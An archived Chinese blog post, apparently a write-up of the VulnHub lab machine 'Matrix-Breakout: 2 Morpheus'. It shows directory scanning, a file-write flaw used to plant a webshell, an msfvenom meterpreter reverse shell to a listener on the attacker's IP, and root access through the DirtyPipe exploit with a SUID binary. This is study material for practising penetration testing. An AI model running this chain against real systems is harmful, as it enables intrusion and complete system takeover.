---
title: 'Matrix-Breakout: 2 Morpheus 实战'
author: kanade-chan
blog_name: KanaDE Notes
blog_url: https://kanade-chan.top/
source_url: https://kanade-chan.top/ctf/Matrix-Breakout%202%20Morpheus%20%E5%AE%9E%E6%88%98.html
published_at: '2026-10-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Writeup
- VulnHub
- 网络安全
summary: 很简单的靶机，只需要一个够好的扫描字典即可练习 信息搜集 惯例先nmap扫主机ip和端口 image-20250402172749385image-20250402172749385 三个端口开放， ip是192.168.23.163
  22是ssh先不看。80是http，看一下 image-20250402172830...
license: 版权归原作者所有
content_hash: sha256:8d43875787e676d9a62df5db5845645b54f6536f74bbc244c81c40aafcc70b9e
---

> **原文标题**：Matrix-Breakout: 2 Morpheus 实战
> **作者 / 博客**：kanade-chan（[KanaDE Notes](https://kanade-chan.top/)）
> **原文链接**：<https://kanade-chan.top/ctf/Matrix-Breakout%202%20Morpheus%20%E5%AE%9E%E6%88%98.html>
> **发布日期**：2026-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[KanaDE](https://kanade-chan.top/)2026/10/8大约 2 分钟CTFWriteupPentest网络安全VulnHubWriteup

---

很简单的靶机，只需要一个够好的扫描字典即可练习

#

惯例先nmap扫主机ip和端口

```bash
nmap 192.168.23.0/24
```

![image-20250402172749385](./images/01.webp)

image-20250402172749385

三个端口开放， ip是192.168.23.163

22是ssh先不看。80是http，看一下

![image-20250402172830973](./images/02.webp)

image-20250402172830973

没什么信息。看看81端口

![image-20250402172856687](./images/03.webp)

image-20250402172856687

81端口要登录，不知道用户名密码，放弃，还看80端口。

扫一下目录

```bash
dirb http://192.168.23.163/ -X .txt,.php
```

![image-20250402173035179](./images/04.webp)

image-20250402173035179

只有一个robots.txt，看看

![image-20250402173102249](./images/05.webp)

image-20250402173102249

没什么有用的信息。

换一个目录扫描工具，找个更大的字典再扫一遍

```bash
gobuster dir -u http://192.168.23.163/ -x .txt,.php -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
```

![image-20250402173231489](./images/06.webp)

image-20250402173231489

找到了graffiti.php和graffiti.txt，访问graffiti.php看看是什么

![image-20250402173316677](./images/07.webp)

image-20250402173316677

一个简单的输入信息发布挂上去的脚本。试了试没有XSS，换个思路，看一下html源码。

![image-20250402173354759](./images/08.webp)

image-20250402173354759

input标签提示有一个file参数，值为graffiti.txt，请求方式为POST，用burp抓个包看看

![image-20250402173441590](./images/09.webp)

image-20250402173441590

有的，猜测这里是个文件包含漏洞。用php伪协议看看graffiti.php源码能不能获取到。

![image-20250402173638844](./images/10.webp)

image-20250402173638844

获取到了源码

![image-20250402173704928](./images/11.webp)

image-20250402173704928

那就好办了。写个一句话，挂到一个新的php上去

![image-20250402173817949](./images/12.webp)

image-20250402173817949

然后send，用蚁剑连一下。

![image-20250402173908643](./images/13.webp)

image-20250402173908643

msfvenom写个反弹shell

```bash
msfvenom -p php/meterpreter/reverse_tcp
```

一般默认即可，ip就是你的攻击机ip，端口默认4444。把生成的反弹shell挂到backdoor.php上去

![image-20250402174105719](./images/14.webp)

image-20250402174105719

msfconsole准备监听

```bash
msfconsole
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST 192.168.23.159
set LPORT 4444
run
```

访问靶机上挂了反弹shell的php，也就是<http://192.168.23.163/backdoor.php>

![image-20250402174312159](./images/15.webp)

image-20250402174312159

监听成功，写个交互，然后看一下内核版本

```bash
ls /boot
```

![image-20250402174405468](./images/16.webp)

image-20250402174405468

linux 5.10内核，找个PoC跑一下

```bash
searchsploit linux 5.10
# Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (DirtyPipe)                   | linux/local/50808.c
searchsploit -m linux/local/50808.c
gcc 50808.c -o 50808 -static
```

编译好后在蚁剑那边传上去

然后赋一个可执行权限

```bash
chmod +x 50808
```

PoC需要一个具有 SUID 权限的文件才能提取。找一下有没有

```bash
find / -perm -u=s -type f 2>/dev/null
```

![image-20250402174738541](./images/17.webp)

image-20250402174738541

有的兄弟，有的

那就随便找一个作为参数

```bash
./50808 /usr/bin/su
```

![image-20250402174820598](./images/18.webp)

image-20250402174820598

成功提权

最近更新: 2026/12/23 14:20

贡献者: NAC_PROMIX,kanaDE

[上一页

LitCTF Pwn Writeup](/ctf/LitCTF-Pwn.html)[下一页

mercy靶机实战](/ctf/mercy%E9%9D%B6%E6%9C%BA%E5%AE%9E%E6%88%98.html)
